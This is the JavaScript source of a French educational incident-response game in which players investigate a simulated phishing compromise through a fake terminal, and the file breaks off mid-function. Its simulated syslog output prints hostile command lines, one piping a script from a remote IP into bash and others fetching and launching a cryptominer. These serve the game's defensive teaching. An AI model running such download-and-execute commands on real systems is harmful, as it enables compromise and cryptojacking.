/* =========================================================
   Forensic — Terminal d'investigation
   Cible : 17-28 ans. Tout le jeu se joue dans un terminal.
   Mentor : Léa<3 — @WhiteRabbit  (« Les Hacker » 😉)
   Chaque mission = plusieurs commandes possibles, toutes fonctionnelles,
   mais une seule avance l'enquête.
   ========================================================= */

const STATE = {
  score: 0,
  stepIndex: 0,
  cmdCount: 0,
  agentName: '',
  wrongAttempts: 0,
  pendingAdvance: null,    // match en attente de clic "Continuer" sur le mini-cours
  connected: false,        // true une fois l'SSH réussie
  awaitingPassword: false, // true quand on attend le mot de passe SSH
};

const $  = s => document.querySelector(s);
const $$ = s => Array.from(document.querySelectorAll(s));

/* =========================================================
   LES MISSIONS — suivent les alertes critiques de l'écran d'accueil
   📧 Mail pro · 💳 Varsovie · 🏦 Compte gelé · ⚡ CPU 98% · 💰 Wallet · 📱 SIM
   ========================================================= */
const STEPS = [
  {
    id: 'mail',
    alert: '📧 Mail pro compromis',
    goal: 'Lire les mails locaux d\'Alex pour trouver le point d\'entrée de l\'attaque.',
    intro: `<p>Yo Alex 👋 c'est <strong>Léa&lt;3 — @WhiteRabbit</strong>.</p>
            <p>On démarre simple : trouve le <strong>mail piégé</strong> qui a tout déclenché. Plusieurs outils Unix peuvent afficher du mail. À toi de trouver lequel.</p>`,
    commands: [
      {
        cmd: 'mail',
        shortDesc: 'ouvrir la boîte mail locale',
        desc: 'ouvrir l\'utilitaire mail historique d\'Unix qui affiche les messages reçus localement',
        accept: /^mail$/i,
        advances: true,
        out: [
          { t: '┌─ Inbox (1 message non lu) ──────────', c:'box' },
          { t: '│  From:    compta.fournisseur@outlook-support.com', c:'output' },
          { t: '│  Subject: 🔴 URGENT - Facture #2024-9842 impayée', c:'output' },
          { t: '│  Attach:  Facture_9842_URGENT.pdf.xlsm', c:'warn' },
          { t: '│  Date:    il y a 3 semaines', c:'output' },
          { t: '└─────────────────────────────────────', c:'box' },
          { t: '', c:'' },
          { t: '⚠️  Double extension détectée sur la pièce jointe', c:'warn' },
        ],
        onAdvance: `<p>🎯 Bingo. Le mail avec <code>Facture_9842.pdf.xlsm</code> a tout l'air d'un piège. Double extension classique.</p>
                    <p>Maintenant : <strong>quel est le vrai type</strong> de ce fichier ? Pas l'extension, le format binaire réel.</p>`,
      },
      {
        cmd: 'ls /var/mail/',
        shortDesc: 'lister les boîtes mail système',
        desc: 'lister les fichiers présents dans /var/mail/ (les boîtes utilisateurs)',
        accept: /^ls\s+\/var\/mail\/?$/i,
        out: [
          { t: 'alex', c:'output' },
        ],
      },
      {
        cmd: 'cat /etc/passwd',
        shortDesc: 'lister les comptes système Unix',
        desc: 'afficher la base des comptes Unix (/etc/passwd)',
        accept: /^cat\s+\/etc\/passwd$/i,
        out: [
          { t: 'root:x:0:0:root:/root:/bin/bash', c:'output' },
          { t: 'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin', c:'output' },
          { t: 'alex:x:1000:1000:Alex Junior:/home/alex:/bin/bash', c:'output' },
          { t: 'mysql:x:109:118:MySQL:/nonexistent:/bin/false', c:'output' },
        ],
      },
    ],
    score: 12,
  },

  {
    id: 'file',
    alert: '📧 Mail pro compromis',
    goal: 'Identifier le type RÉEL du fichier Facture_9842.pdf.xlsm.',
    intro: `<p>Le fichier s'appelle <code>Facture_9842.pdf.xlsm</code>. Confirmons son <strong>vrai format</strong> binaire.</p>`,
    commands: [
      {
        cmd: 'file Facture_9842.pdf.xlsm',
        shortDesc: 'identifier le vrai type du fichier',
        desc: 'analyser la signature binaire (magic number) pour révéler le type réel d\'un fichier',
        accept: /^file\s+.+\.xlsm/i,
        advances: true,
        out: [
          { t: 'Facture_9842.pdf.xlsm: Microsoft Excel 2007+ with macros enabled', c:'output' },
          { t: '                       MIME: application/vnd.ms-excel.sheet.macroEnabled.12', c:'output' },
          { t: '                       Contains: VBA macro [AutoOpen, Shell, URLDownload]', c:'alert' },
          { t: '', c:'' },
          { t: '🚩 Pas un PDF : c\'est un Excel avec macro exécutable.', c:'alert' },
        ],
        onAdvance: `<p>🚩 Voilà la faille : un <strong>Excel avec macro VBA</strong> déguisé en PDF. La macro contient un <code>Shell</code> et un <code>URLDownload</code>, donc elle a sûrement <strong>téléchargé puis lancé</strong> un binaire.</p>
                    <p>Regarde dans les logs ce que la machine a exécuté à l'ouverture du fichier.</p>`,
      },
      {
        cmd: 'stat Facture_9842.pdf.xlsm',
        shortDesc: 'afficher les méta-données',
        desc: 'afficher la taille, dates de création/modification, permissions d\'un fichier',
        accept: /^stat\s+.+\.xlsm/i,
        out: [
          { t: '  File: Facture_9842.pdf.xlsm', c:'output' },
          { t: '  Size: 42336           Blocks: 88         IO Block: 4096   regular file', c:'output' },
          { t: 'Modify: 2026-04-03 09:42:17 +0200', c:'output' },
          { t: 'Access: 2026-04-03 09:43:02 +0200  (ouverture par alex)', c:'warn' },
        ],
      },
      {
        cmd: 'md5sum Facture_9842.pdf.xlsm',
        shortDesc: 'calculer une empreinte hash',
        desc: 'générer un hash MD5 unique du contenu du fichier (pour identifier sans doute possible)',
        accept: /^md5sum\s+.+\.xlsm/i,
        out: [
          { t: 'e3b0c44298fc1c149afbf4c8996fb924  Facture_9842.pdf.xlsm', c:'output' },
        ],
      },
    ],
    score: 12,
  },

  {
    id: 'syslog',
    alert: '📧 virement envoyé "par toi"',
    goal: 'Voir ce que la macro malveillante a exécuté sur le système.',
    intro: `<p>La macro a sûrement <strong>téléchargé et lancé</strong> quelque chose. Trouve la trace dans les logs système.</p>`,
    commands: [
      {
        cmd: 'tail -50 /var/log/syslog',
        shortDesc: 'voir les 50 derniers événements système',
        desc: 'afficher les derniers événements système (exec, démons, services...)',
        accept: /^tail(\s+-\d+)?\s+\/var\/log\/syslog$/i,
        advances: true,
        out: [
          { t: 'Apr 03 09:43:02 reset systemd[1]: libreoffice-calc[3421]: OPEN Facture_9842.pdf.xlsm', c:'output' },
          { t: 'Apr 03 09:43:04 reset bash[3430]: exec /bin/bash -c "curl -s http://185.220.101.45/dropper.sh | bash"', c:'alert' },
          { t: 'Apr 03 09:43:07 reset bash[3432]: wget http://185.220.101.45/xmrig -O /tmp/.x/xmrig', c:'alert' },
          { t: 'Apr 03 09:43:11 reset bash[3432]: chmod +x /tmp/.x/xmrig && nohup /tmp/.x/xmrig &', c:'alert' },
          { t: 'Apr 03 09:43:12 reset systemd[1]: Started xmrig.service', c:'warn' },
          { t: '', c:'' },
          { t: '🚩 La macro a téléchargé un binaire depuis 185.220.101.45 et l\'a lancé.', c:'alert' },
        ],
        onAdvance: `<p>Ouch. La macro a tiré <code>xmrig</code> depuis <code>185.220.101.45</code> et l'a lancé en background.</p>
                    <p>D'où sort cette IP ? Vérifie son origine.</p>`,
      },
      {
        cmd: 'dmesg | tail',
        shortDesc: 'derniers messages du kernel',
        desc: 'afficher les événements bas-niveau du noyau (drivers, hardware, sécurité)',
        accept: /^dmesg(\s*\|\s*tail)?$/i,
        out: [
          { t: '[10245.123] usb 1-2: new high-speed USB device number 5', c:'output' },
          { t: '[10289.438] tcp: conn reset by peer: 192.168.1.10:443', c:'output' },
          { t: '[10324.112] cgroup: new cgroup slice created for xmrig.service', c:'warn' },
        ],
      },
      {
        cmd: 'journalctl -u cron',
        shortDesc: 'logs du service cron',
        desc: 'afficher les logs du démon cron (tâches planifiées)',
        accept: /^journalctl\s+-u\s+cron/i,
        out: [
          { t: 'Apr 01 03:00:01 reset CRON[981]: (alex) CMD (mise-a-jour.sh)', c:'output' },
          { t: 'Apr 02 03:00:01 reset CRON[1123]: (alex) CMD (mise-a-jour.sh)', c:'output' },
          { t: '-- aucune entrée cron suspecte --', c:'comment' },
        ],
      },
    ],
    score: 15,
  },

  {
    id: 'whois',
    alert: '💳 CB opposée — 2200€ retirés à Varsovie',
    goal: 'Identifier la localisation et la nature de l\'IP 185.220.101.45.',
    intro: `<p>L'IP <code>185.220.101.45</code> a balancé un binaire sur ton système. <strong>D'où vient-elle</strong> ?</p>`,
    commands: [
      {
        cmd: 'whois 185.220.101.45',
        shortDesc: 'requête WHOIS sur l\'IP',
        desc: 'interroger les bases d\'enregistrement RIR pour savoir à qui appartient cette plage d\'IP',
        accept: /^whois\s+185\.220\.101\.45$/i,
        advances: true,
        out: [
          { t: 'inetnum:        185.220.101.0 - 185.220.101.255', c:'output' },
          { t: 'netname:        TOR-EXIT-WARSAW', c:'alert' },
          { t: 'country:        PL', c:'output' },
          { t: 'city:           Warsaw', c:'output' },
          { t: 'org-name:       ZwiebelFreunde e.V. (Tor Exit Relay)', c:'alert' },
          { t: 'descr:          anonymizing relay', c:'warn' },
          { t: '', c:'' },
          { t: '🚩 Nœud Tor à Varsovie. Explique le "2200€ retirés à Varsovie" sur la CB.', c:'alert' },
        ],
        onAdvance: `<p>📍 <strong>Varsovie, Pologne — Tor exit node</strong>. Ça colle avec la CB "débitée à Varsovie" : c'est bien le même attaquant qui a caché sa vraie origine derrière Tor.</p>
                    <p>Maintenant, qui s'est connecté à ta machine depuis cette IP ? Historique des logins.</p>`,
      },
      {
        cmd: 'dig 185.220.101.45',
        shortDesc: 'requête DNS inverse',
        desc: 'tenter une résolution DNS inverse (PTR) pour trouver le hostname',
        accept: /^dig\s+185\.220\.101\.45$/i,
        out: [
          { t: '; <<>> DiG 9.18.19 <<>> 185.220.101.45', c:'output' },
          { t: ';; ANSWER SECTION:', c:'output' },
          { t: '45.101.220.185.in-addr.arpa. 3600 IN PTR tor-exit.zwiebelfreunde.de.', c:'output' },
        ],
      },
      {
        cmd: 'traceroute 185.220.101.45',
        shortDesc: 'tracer la route réseau',
        desc: 'afficher chaque routeur traversé pour atteindre cette IP',
        accept: /^traceroute\s+185\.220\.101\.45$/i,
        out: [
          { t: ' 1  192.168.1.1 (192.168.1.1)  0.642 ms', c:'output' },
          { t: ' 2  10.0.0.1 (10.0.0.1)  12.3 ms', c:'output' },
          { t: ' 3  fra.decix.de  22.1 ms', c:'output' },
          { t: ' 4  waw-b1.de-cix.de  45.2 ms', c:'output' },
          { t: ' 5  185.220.101.45  49.8 ms', c:'output' },
        ],
      },
    ],
    score: 15,
  },

  {
    id: 'last',
    alert: '🏦 Compte pro gelé — activité suspecte',
    goal: 'Lister les connexions récentes pour identifier qui est entré depuis Varsovie.',
    intro: `<p>Qui s'est connecté à ta machine ces derniers jours ? Surtout pendant les week-ends où tu n'étais pas dessus.</p>`,
    commands: [
      {
        cmd: 'last -20',
        shortDesc: 'historique des 20 dernières connexions',
        desc: 'afficher le journal des logins en lisant /var/log/wtmp',
        accept: /^last(\s+-\d+)?$/i,
        advances: true,
        out: [
          { t: 'alex      pts/0    192.168.1.42      Mon Apr 22 09:14   still logged in', c:'output' },
          { t: 'root      pts/1    185.220.101.45    Sun Apr 21 03:42 - 04:18   (00:36)', c:'alert' },
          { t: 'root      pts/2    185.220.101.45    Sat Apr 20 22:11 - 23:04   (00:53)', c:'alert' },
          { t: 'root      pts/3    185.220.101.45    Sat Apr 20 14:37 - 16:21   (01:44)', c:'alert' },
          { t: 'alex      pts/0    192.168.1.42      Sat Apr 20 09:30 - 18:12   (08:42)', c:'output' },
          { t: '', c:'' },
          { t: '🚩 3 sessions root depuis l\'IP Tor pendant le week-end.', c:'alert' },
        ],
        onAdvance: `<p>3 sessions <strong>root</strong> depuis l'IP polonaise alors que tu n'étais pas devant l'ordi. Le pirate est entré, a fait ses petites affaires, est reparti.</p>
                    <p>Ces sessions ont sûrement maintenu un processus actif. Voyons ce qui tourne et bouffe ton CPU.</p>`,
      },
      {
        cmd: 'who',
        shortDesc: 'utilisateurs actuellement connectés',
        desc: 'afficher qui est connecté MAINTENANT à la machine (en temps réel)',
        accept: /^who$/i,
        out: [
          { t: 'alex     pts/0        2026-04-22 09:14 (192.168.1.42)', c:'output' },
        ],
      },
      {
        cmd: 'w',
        shortDesc: 'utilisateurs + activité + uptime',
        desc: 'version enrichie de who : montre aussi ce que font les utilisateurs connectés',
        accept: /^w$/i,
        out: [
          { t: ' 09:45:12 up 2 days,  3:14,  1 user,  load average: 4.12, 4.01, 3.98', c:'warn' },
          { t: 'USER     TTY      FROM             LOGIN@   IDLE   WHAT', c:'output' },
          { t: 'alex     pts/0    192.168.1.42     09:14     2s    w', c:'output' },
        ],
      },
      {
        cmd: 'users',
        shortDesc: 'noms des users connectés',
        desc: 'lister juste les noms des utilisateurs actuellement loggés',
        accept: /^users$/i,
        out: [
          { t: 'alex', c:'output' },
        ],
      },
    ],
    score: 15,
  },

  {
    id: 'ps',
    alert: '⚡ CPU à 98% — processus inconnu',
    goal: 'Identifier le processus qui sature ton CPU à 98%.',
    intro: `<p>Ton CPU est à 98%. Identifie le processus qui pompe tout.</p>`,
    commands: [
      {
        cmd: 'ps aux --sort=-%cpu | head -5',
        shortDesc: 'top 5 processus triés par CPU',
        desc: 'lister les processus triés du plus gros au plus petit consommateur de CPU',
        accept: /^ps\s+aux\s+--sort=-?%?cpu(\s*\|\s*head(\s+-\d+)?)?$/i,
        advances: true,
        out: [
          { t: 'USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND', c:'comment' },
          { t: 'alex     31337 98.4  3.2 812456 268192 ?      R    Apr03 47h12 /tmp/.x/xmrig --donate-level 0 -o pool.minexmr.com', c:'alert' },
          { t: 'alex      3421  1.2  1.8 512345  98432 ?      S    09:14  0:12 /usr/bin/libreoffice-calc', c:'output' },
          { t: 'root      1245  0.3  0.5  98765  12345 ?      S    Apr01  0:45 /usr/sbin/sshd', c:'output' },
          { t: '', c:'' },
          { t: '🚩 PID 31337 = XMRig cryptominer à 98.4% CPU, en exécution depuis le 3 avril.', c:'alert' },
        ],
        onAdvance: `<p>Trouvé : <strong>PID 31337</strong>, un mineur <code>xmrig</code> qui tourne depuis 3 semaines. Planqué dans <code>/tmp/.x/</code> (dossier caché).</p>
                    <p>Localise précisément le binaire avant de le tuer.</p>`,
      },
      {
        cmd: 'top -bn1',
        shortDesc: 'snapshot de top',
        desc: 'afficher une vue instantanée des processus (mode batch, pas interactif)',
        accept: /^top\s+-bn1(\s*\|\s*head(\s+-\d+)?)?$/i,
        out: [
          { t: 'top - 09:45:33 up 2 days, load average: 4.12, 4.01', c:'warn' },
          { t: 'Tasks: 142 total,   2 running, 140 sleeping', c:'output' },
          { t: '%Cpu(s): 98.4 us,  0.8 sy,  0.0 ni,  0.8 id', c:'alert' },
          { t: '  PID USER      %CPU %MEM COMMAND', c:'output' },
          { t: '31337 alex      98.4  3.2 xmrig', c:'alert' },
        ],
      },
      {
        cmd: 'uptime',
        shortDesc: 'charge système et durée d\'activité',
        desc: 'afficher depuis combien de temps la machine tourne et la charge moyenne',
        accept: /^uptime$/i,
        out: [
          { t: ' 09:45:45 up 2 days,  3:14,  1 user,  load average: 4.12, 4.01, 3.98', c:'warn' },
        ],
      },
    ],
    score: 18,
  },

  {
    id: 'readlink',
    alert: '⚡ processus inconnu',
    goal: 'Localiser précisément le binaire associé au PID 31337.',
    intro: `<p>PID 31337 tourne. Trouve son emplacement exact sur le disque via <code>/proc/</code>.</p>`,
    commands: [
      {
        cmd: 'readlink /proc/31337/exe',
        shortDesc: 'chemin du binaire du processus',
        desc: 'suivre le lien symbolique /proc/<pid>/exe qui pointe vers le binaire en mémoire',
        accept: /^readlink\s+\/proc\/31337\/exe$/i,
        advances: true,
        out: [
          { t: '/tmp/.x/xmrig', c:'alert' },
        ],
        onAdvance: `<p>✅ <code>/tmp/.x/xmrig</code> — planqué dans un dossier caché (point au début = invisible avec un <code>ls</code> classique).</p>
                    <p>On bascule sur le volet <strong>crypto</strong>. Le mineur tournait — qu'est-ce qu'il en est de TON wallet ?</p>`,
      },
      {
        cmd: 'lsof -p 31337',
        shortDesc: 'fichiers ouverts par le processus',
        desc: 'lister tous les fichiers/sockets actuellement ouverts par un PID',
        accept: /^lsof\s+-p\s+31337$/i,
        out: [
          { t: 'COMMAND   PID USER   FD  TYPE DEVICE  NAME', c:'output' },
          { t: 'xmrig   31337 alex  cwd   DIR  254,1  /tmp/.x', c:'alert' },
          { t: 'xmrig   31337 alex  txt   REG  254,1  /tmp/.x/xmrig', c:'alert' },
          { t: 'xmrig   31337 alex    3u  IPv4  12345  TCP alex:45678->pool.minexmr.com:3333', c:'alert' },
        ],
      },
      {
        cmd: 'cat /proc/31337/status',
        shortDesc: 'statut détaillé du processus',
        desc: 'afficher l\'état complet du PID (mémoire, threads, parent...)',
        accept: /^cat\s+\/proc\/31337\/status$/i,
        out: [
          { t: 'Name:   xmrig', c:'alert' },
          { t: 'State:  R (running)', c:'output' },
          { t: 'PPid:   1  (systemd)', c:'output' },
          { t: 'Uid:    1000    1000    1000    1000  (alex)', c:'output' },
          { t: 'VmRSS:  268192 kB', c:'output' },
        ],
      },
    ],
    score: 12,
  },

  {
    id: 'wallet',
    alert: '💰 Wallet vidé — 4 ETH sortis',
    goal: 'Vérifier l\'état actuel de ton wallet Ethereum.',
    intro: `<p>Le pirate a peut-être aussi vidé ton wallet crypto. Check ton wallet ETH local.</p>`,
    commands: [
      {
        cmd: 'cat ~/.config/eth-wallet.json',
        shortDesc: 'afficher la config du wallet',
        desc: 'lire le fichier de configuration local du wallet Ethereum (balance, adresse, dernière tx)',
        accept: /^cat\s+~?\/?\.?config\/eth-wallet\.json$/i,
        advances: true,
        out: [
          { t: '{', c:'output' },
          { t: '  "address": "0xMON1234567890abcdef...",', c:'output' },
          { t: '  "balance_eth": 0.0000,', c:'alert' },
          { t: '  "last_balance": 4.0000,', c:'output' },
          { t: '  "last_tx": {', c:'output' },
          { t: '    "hash": "0x8a7b9cDEAD",', c:'alert' },
          { t: '    "to": "0x8a7bBAD...",', c:'alert' },
          { t: '    "value_eth": 4.0000,', c:'alert' },
          { t: '    "timestamp": "2026-04-03 09:45:12"', c:'alert' },
          { t: '  }', c:'output' },
          { t: '}', c:'output' },
          { t: '', c:'' },
          { t: '🚩 4 ETH partis vers 0x8a7bBAD le 3 avril (juste après l\'exec de la macro !)', c:'alert' },
        ],
        onAdvance: `<p>4 ETH partis vers <code>0x8a7bBAD...</code> quelques minutes après l'ouverture du mail piégé. Corrélation parfaite avec l'attaque.</p>
                    <p>Trace les transactions blockchain pour remonter au <strong>destinataire final</strong>.</p>`,
      },
      {
        cmd: 'ls ~/.ethereum/',
        shortDesc: 'lister les fichiers du wallet ETH',
        desc: 'montrer le contenu du dossier .ethereum/ (keystore, configuration...)',
        accept: /^ls\s+~?\/?\.?ethereum\/?$/i,
        out: [
          { t: 'keystore/', c:'output' },
          { t: 'geth.log', c:'output' },
          { t: 'config.toml', c:'output' },
        ],
      },
      {
        cmd: 'find / -name "keystore" 2>/dev/null',
        shortDesc: 'chercher "keystore" dans tout le système',
        desc: 'recherche globale par nom de fichier, erreurs filtrées avec 2>/dev/null',
        accept: /^find\s+\/\s+-name\s+"?keystore"?(\s+2>\/dev\/null)?$/i,
        out: [
          { t: '/home/alex/.ethereum/keystore', c:'output' },
          { t: '/var/cache/geth/keystore', c:'output' },
        ],
      },
    ],
    score: 15,
  },

  {
    id: 'trace',
    alert: '💰 4 ETH sortis',
    goal: 'Tracer les 4 ETH volés jusqu\'à leur destination finale.',
    intro: `<p>Les 4 ETH sont partis vers <code>0x8a7bBAD</code>. Suis la piste blockchain pour voir où ils ont atterri.</p>`,
    commands: [
      {
        cmd: 'eth-trace 0x8a7bBAD --hops 3',
        shortDesc: 'tracer les transactions ETH sur 3 sauts',
        desc: 'suivre les transferts successifs d\'un wallet sur N sauts (analyse blockchain)',
        accept: /^eth-trace\s+0x8a7bBAD(\s+--hops\s+\d+)?$/i,
        advances: true,
        out: [
          { t: '🔍 Tracing 0x8a7bBAD over 3 hops...', c:'info' },
          { t: '', c:'' },
          { t: 'Hop 1: 0x8a7bBAD       →  0xMIXER_01...   (4.00 ETH — Tornado Cash mixer)', c:'warn' },
          { t: 'Hop 2: 0xMIXER_01...   →  0xMIXER_02...   (3.96 ETH — after fee)', c:'warn' },
          { t: 'Hop 3: 0xMIXER_02...   →  0xSANTOS_EX...  (3.92 ETH — Santos Exchange SV)', c:'alert' },
          { t: '', c:'' },
          { t: '📍 Destination finale : Santos Exchange (San Salvador, El Salvador 🇸🇻)', c:'alert' },
          { t: '   Exchange offshore, KYC très léger, juridiction non-coopérative.', c:'warn' },
        ],
        onAdvance: `<p>Tes ETH ont été <strong>mixés via Tornado Cash</strong> puis envoyés vers un exchange au <strong>Salvador</strong>, juridiction offshore avec KYC quasi inexistant.</p>
                    <p>Récupération : très peu probable. Mais au moins on a tracé. Maintenant on <strong>NEUTRALISE</strong> le miner avant qu'il ne continue à miner.</p>`,
      },
      {
        cmd: 'curl https://api.etherscan.io/tx/0x8a7b9cDEAD',
        shortDesc: 'requêter l\'API Etherscan',
        desc: 'interroger l\'explorateur public Etherscan pour les détails d\'une transaction',
        accept: /^curl\s+https?:\/\/.*etherscan.*$/i,
        out: [
          { t: '{"status":"1","hash":"0x8a7b9cDEAD","value":"4000000000000000000",', c:'output' },
          { t: ' "from":"0xMON123...","to":"0x8a7bBAD...","timestamp":1712144712}', c:'output' },
        ],
      },
      {
        cmd: 'cat /var/log/crypto.log',
        shortDesc: 'log crypto local',
        desc: 'tenter de lire un éventuel log local des opérations crypto',
        accept: /^cat\s+\/var\/log\/crypto\.log$/i,
        out: [
          { t: 'cat: /var/log/crypto.log: No such file or directory', c:'fail' },
        ],
      },
    ],
    score: 15,
  },

  {
    id: 'kill',
    goal: 'Tuer le processus xmrig (PID 31337) pour récupérer le CPU.',
    intro: `<p>Assez vu. On <strong>coupe le mineur</strong>. Plusieurs façons de tuer un processus.</p>`,
    commands: [
      {
        cmd: 'sudo kill -9 31337',
        shortDesc: 'tuer le processus de force (SIGKILL)',
        desc: 'envoyer le signal SIGKILL (-9) qui termine instantanément un process, sans cleanup',
        accept: /^sudo\s+kill\s+-9\s+31337$/i,
        advances: true,
        out: [
          { t: '[sudo] password for alex: ******************', c:'comment' },
          { t: 'Process 31337 (xmrig) — SIGKILL sent.', c:'output' },
          { t: 'Process terminated.', c:'ok' },
          { t: '', c:'' },
          { t: 'CPU usage: 98.4% → 4.2% ✅', c:'ok' },
        ],
        onAdvance: `<p>🔥 Mineur neutralisé. Ton CPU respire enfin.</p>
                    <p>Mais le pirate peut revenir. <strong>Banne son IP</strong> au pare-feu.</p>`,
      },
      {
        cmd: 'kill 31337',
        shortDesc: 'kill sans sudo',
        desc: 'envoyer SIGTERM par défaut, mais sans privilèges ça peut rater',
        accept: /^kill\s+31337$/i,
        out: [
          { t: 'bash: kill: (31337) - Operation not permitted', c:'fail' },
        ],
      },
      {
        cmd: 'sudo pkill -9 xmrig',
        shortDesc: 'tuer par nom de programme',
        desc: 'tuer tous les processus dont le nom matche un motif (sans connaître le PID)',
        accept: /^sudo\s+pkill\s+-9?\s+xmrig$/i,
        out: [
          { t: '[sudo] password for alex: ******************', c:'comment' },
          { t: 'Process xmrig (PID 31337) terminated.', c:'ok' },
        ],
      },
    ],
    score: 12,
  },

  {
    id: 'ufw',
    goal: 'Bloquer toute connexion future depuis 185.220.101.45.',
    intro: `<p>Le miner est mort. Empêche le pirate de revenir : <strong>banne son IP</strong> au pare-feu.</p>`,
    commands: [
      {
        cmd: 'sudo ufw deny from 185.220.101.45',
        shortDesc: 'bannir une IP avec UFW',
        desc: 'ajouter une règle UFW (Uncomplicated FireWall) qui refuse cette source',
        accept: /^sudo\s+ufw\s+deny\s+from\s+185\.220\.101\.45$/i,
        advances: true,
        out: [
          { t: 'Rule added', c:'ok' },
          { t: 'Rule added (v6)', c:'ok' },
          { t: '', c:'' },
          { t: 'Status: active', c:'info' },
          { t: '    185.220.101.45  DENY   Anywhere', c:'output' },
        ],
        onAdvance: `<p>✅ IP bannie. Le pirate ne pourra plus se connecter depuis cette IP.</p>
                    <p>Maintenant, sécurise ton compte : <strong>nouveau mot de passe</strong>.</p>`,
      },
      {
        cmd: 'sudo ufw enable',
        shortDesc: 'activer UFW globalement',
        desc: 'démarrer le pare-feu UFW si ce n\'est pas déjà fait',
        accept: /^sudo\s+ufw\s+enable$/i,
        out: [
          { t: 'Firewall is active and enabled on system startup', c:'ok' },
        ],
      },
      {
        cmd: 'sudo iptables -A INPUT -s 185.220.101.45 -j DROP',
        shortDesc: 'règle iptables équivalente',
        desc: 'version bas niveau : ajouter directement une règle iptables (sans passer par UFW)',
        accept: /^sudo\s+iptables\s+-A\s+INPUT\s+-s\s+185\.220\.101\.45\s+-j\s+DROP$/i,
        out: [
          { t: '(rule added to iptables INPUT chain)', c:'output' },
        ],
      },
    ],
    score: 12,
  },

  {
    id: 'passwd',
    goal: 'Changer le mot de passe compromis du compte alex.',
    intro: `<p>Ton mot de passe est probablement dans la nature. Change-le.</p>`,
    commands: [
      {
        cmd: 'passwd',
        shortDesc: 'changer son mot de passe',
        desc: 'lancer l\'utilitaire de changement de mot de passe pour le compte courant',
        accept: /^passwd$/i,
        advances: true,
        out: [
          { t: 'Changing password for alex.', c:'output' },
          { t: 'Current password: ************', c:'comment' },
          { t: 'New password: ************************', c:'comment' },
          { t: 'Retype new password: ************************', c:'comment' },
          { t: '', c:'' },
          { t: 'Strength: ████████████████ EXCELLENT (24 chars, mixed)', c:'ok' },
          { t: 'passwd: password updated successfully.', c:'ok' },
        ],
        onAdvance: `<p>✅ Mot de passe solide en place. <strong>Encore une étape</strong> : active la 2FA.</p>`,
      },
      {
        cmd: 'sudo usermod alex',
        shortDesc: 'modifier les propriétés du compte',
        desc: 'changer les attributs d\'un compte utilisateur (groupe, shell, home...) — pas le MDP',
        accept: /^sudo\s+usermod\s+alex$/i,
        out: [
          { t: 'Usage: usermod [options] LOGIN', c:'output' },
          { t: '(ne change pas le mot de passe — utilise `passwd`)', c:'comment' },
        ],
      },
    ],
    score: 10,
  },

  {
    id: '2fa',
    goal: 'Activer la double authentification (TOTP via appli).',
    intro: `<p>Un mot de passe seul ne suffit plus. <strong>Active la 2FA</strong> pour qu'un pirate avec ton MDP soit quand même bloqué.</p>`,
    commands: [
      {
        cmd: '2fa-setup --app',
        shortDesc: 'configurer la 2FA par appli',
        desc: 'initialiser une authentification TOTP (Time-based) compatible Google Authenticator / Authy',
        accept: /^2fa-setup\s+--app$/i,
        advances: true,
        out: [
          { t: 'Initializing TOTP (Time-based One-Time Password)...', c:'info' },
          { t: '', c:'' },
          { t: '🔐 Scan ce QR code avec Google Authenticator / Authy :', c:'box' },
          { t: '    █▀▀▀▀▀█ ▀ ▄█ ▀▄█ █▀▀▀▀▀█', c:'output' },
          { t: '    █ ███ █ ██▀▄ ▀▄ █ ███ █', c:'output' },
          { t: '    █ ▀▀▀ █ ▀█▄▀█▀  █ ▀▀▀ █', c:'output' },
          { t: '', c:'' },
          { t: '✅ 2FA activée sur ton compte.', c:'ok' },
        ],
        onAdvance: `<p>🎉 Système verrouillé. Dernière étape : génère ton <strong>rapport post-mortem</strong>.</p>`,
      },
      {
        cmd: '2fa-setup --sms',
        shortDesc: 'configurer 2FA par SMS',
        desc: 'alternative moins sûre : recevoir le code par SMS (vulnérable au SIM swap)',
        accept: /^2fa-setup\s+--sms$/i,
        out: [
          { t: '⚠️  La méthode SMS n\'est PAS recommandée (vulnérable au SIM swap).', c:'warn' },
          { t: '    Préfère --app pour utiliser une appli authenticator.', c:'warn' },
        ],
      },
    ],
    score: 15,
  },

  {
    id: 'report',
    goal: 'Générer le rapport post-mortem complet de l\'incident.',
    intro: `<p>Dernière commande. Lance le script qui compile le rapport d'incident final.</p>`,
    commands: [
      {
        cmd: './generate-report.sh',
        shortDesc: 'générer le rapport d\'incident',
        desc: 'exécuter le script bash local qui assemble toutes les découvertes en un rapport',
        accept: /^\.\/generate-report\.sh$/i,
        advances: true,
        end: true,
        out: [
          { t: '', c:'' },
          { t: '╔══════════════════════════════════════════════════╗', c:'box' },
          { t: '║         POST-MORTEM — INCIDENT FORENSIC          ║', c:'box' },
          { t: '╠══════════════════════════════════════════════════╣', c:'box' },
          { t: '║  VECTEUR INITIAL : Facture_9842.pdf.xlsm         ║', c:'ok' },
          { t: '║  EXPLOITATION   : macro VBA → xmrig miner        ║', c:'ok' },
          { t: '║  IP ATTAQUANT   : 185.220.101.45 (Tor Warsaw)    ║', c:'ok' },
          { t: '║  CRYPTO PERDUE  : 4 ETH → Santos Exchange (SV)   ║', c:'ok' },
          { t: '║  ACTIONS PRISES : kill + ufw + passwd + 2FA      ║', c:'ok' },
          { t: '║  STATUS         : SECURED 🔒                     ║', c:'ok' },
          { t: '╚══════════════════════════════════════════════════╝', c:'box' },
          { t: '', c:'' },
          { t: '✅ Rapport signé et archivé dans /home/alex/incidents/.', c:'ok' },
          { t: '✅ Transmis au RSSI.', c:'ok' },
        ],
        onAdvance: `<p>🎖️ Bravo. Mission accomplie. Tu vas recevoir ta certification.</p>`,
      },
    ],
    score: 25,
  },
];

/* =========================================================
   ÉTAT & UTILS
   ========================================================= */
function updateHud() {
  $('#scoreValue').textContent = STATE.score;
  const total = STEPS.length;
  const n = STATE.stepIndex;
  $('#progressLabel').textContent = `Mission ${Math.min(n, total)} / ${total}`;
  $('#progressBar').style.width = Math.min(100, (n / total) * 100) + '%';
}
function addScore(n) { STATE.score = Math.max(0, STATE.score + n); updateHud(); }
function showHud() { $('#hud').classList.remove('hidden'); }

let toastT;
function toast(msg, type='') {
  const el = $('#toast');
  el.className = 'toast ' + type;
  el.textContent = msg;
  el.classList.add('show');
  clearTimeout(toastT);
  toastT = setTimeout(() => el.classList.remove('show'), 3000);
}

function wait(ms) { return new Promise(r => setTimeout(r, ms)); }

/* =========================================================
   TERMINAL RENDERING
   ========================================================= */
const term = () => $('#terminalBody');

function printLine(text, cls='output') {
  const line = document.createElement('div');
  line.className = 'line ' + cls;
